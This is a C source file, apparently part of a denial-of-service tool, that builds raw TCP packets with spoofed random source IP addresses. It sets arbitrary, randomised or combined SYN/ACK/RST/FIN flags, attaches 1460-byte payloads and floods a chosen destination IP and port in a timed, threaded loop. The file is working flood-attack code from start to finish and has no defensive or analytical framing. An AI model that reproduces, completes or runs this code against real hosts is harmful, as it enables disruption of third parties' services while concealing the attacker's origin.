#include "attack.h"
#include "checksum.h"
#include "utils.h"

void setup_headers(struct iphdr *iph, struct tcphdr *tcph, struct thread_args *args) {
    /**
     * @param iph: (struct iphdr *) Pointer to the IP header to set up.
     * @param tcph: (struct tcphdr *) Pointer to the TCP header to set up.
     * @param args: (struct thread_args *) Pointer to the thread arguments containing destination info.
    */
    memset(iph, 0, sizeof(struct iphdr));
    memset(tcph, 0, sizeof(struct tcphdr));

    char *public_ip = getRandomIP();

    iph->ihl = 5;
    iph->version = 4;
    iph->tos = 0;
    iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr));
    iph->id = htonl(rand());
    iph->frag_off = 0;
    iph->ttl = DEFAULT_TTL;
    iph->protocol = IPPROTO_TCP;
    iph->saddr = inet_addr(public_ip);
    iph->daddr = inet_addr(args->dest_ip);
    iph->check = 0;

    tcph->source = htons(rand() % 65535);
    tcph->dest = htons(args->dest_port);
    tcph->seq = rand();
    tcph->ack_seq = 0;
    tcph->doff = 5;
    tcph->window = htons(rand() % 65535);
}

void send_flag(int sock, struct thread_args *args, struct iphdr *iph, struct tcphdr *tcph, const char *flags, const char *data, int data_len) {
    /**
     * @param sock: (int) The raw socket file descriptor.
     * @param args: (struct thread_args *) Pointer to thread arguments.
     * @param iph: (struct iphdr *) Pointer to the IP header.
     * @param tcph: (struct tcphdr *) Pointer to the TCP header.
     * @param flags: (const char *) String of flags to set in the TCP header.
     * @param data: (const char *) Payload data to append.
     * @param data_len: (int) Length of the payload data.
    */
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_port = htons(args->dest_port);
    dest.sin_addr.s_addr = inet_addr(args->dest_ip);

    for (int i = 0; flags[i] != '\0'; i++) {
        setup_headers(iph, tcph, args);

        tcph->syn = 0;
        tcph->ack = 0;
        tcph->psh = 0;
        tcph->rst = 0;
        tcph->fin = 0;
        tcph->urg = 0;

        switch (flags[i]) {
            case 'S': tcph->syn = 1; break;
            case 'A': tcph->ack = 1; break;
            case 'P': tcph->psh = 1; break;
            case 'R': tcph->rst = 1; break;
            case 'F': tcph->fin = 1; break;
            case 'U': tcph->urg = 1; break;
            case 'Z':
                tcph->syn = rand() % 2;
                tcph->ack = rand() % 2;
                tcph->psh = rand() % 2;
                tcph->rst = rand() % 2;
                tcph->urg = rand() % 2;
                break;
            case 'X':
                tcph->ack = 1;
                tcph->rst = 1;
                break;
            case 'Y':
                tcph->syn = 1;
                tcph->ack = 1;
                break;
            case 'W':
                tcph->psh = 1;
                tcph->ack = 1;
                break;
            case 'V':
                tcph->fin = 1;
                tcph->ack = 1;
                break;
            case 'Q':
                tcph->rst = 1;
                tcph->ack = 1;
                break;
        }

        iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len);

        memcpy((char *)tcph + sizeof(struct tcphdr), data, data_len);

        iph->check = 0;
        iph->check = checksum(iph, iph->ihl * 4);
        tcph->check = 0;
        tcph->check = tcp_checksum(iph, tcph->doff * 4 + data_len, iph, tcph);

        sendto(sock, iph, ntohs(iph->tot_len), 0, (struct sockaddr *)&dest, sizeof(dest));
    }
}

void *send_packets(void *arguments) {
    /**
     * @param arguments: (void *) Pointer to a struct thread_args.
    */
    struct thread_args *args = (struct thread_args *)arguments;

    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (sock < 0) {
        perror("Socket creation failed");
        free(args);
        return NULL;
    }

    int one = 1;
    if (setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("Error setting IP_HDRINCL");
        close(sock);
        free(args);
        return NULL;
    }

    char datagram[MAX_PACKET_SIZE];
    struct iphdr *iph = (struct iphdr *)datagram;
    struct tcphdr *tcph = (struct tcphdr *)(datagram + sizeof(struct iphdr));
    setup_headers(iph, tcph, args);

    char *flag_ptr = args->flags;
    time_t start = time(NULL);
    char *data = generate_payload(1460);
    while (time(NULL) - start < args->seconds) {
        send_flag(sock, args, iph, tcph, flag_ptr, data, 1460);

        if (args->limiter > 0) sleep_ms(args->limiter);
    }

    close(sock);
    free(args);
    return NULL;
}
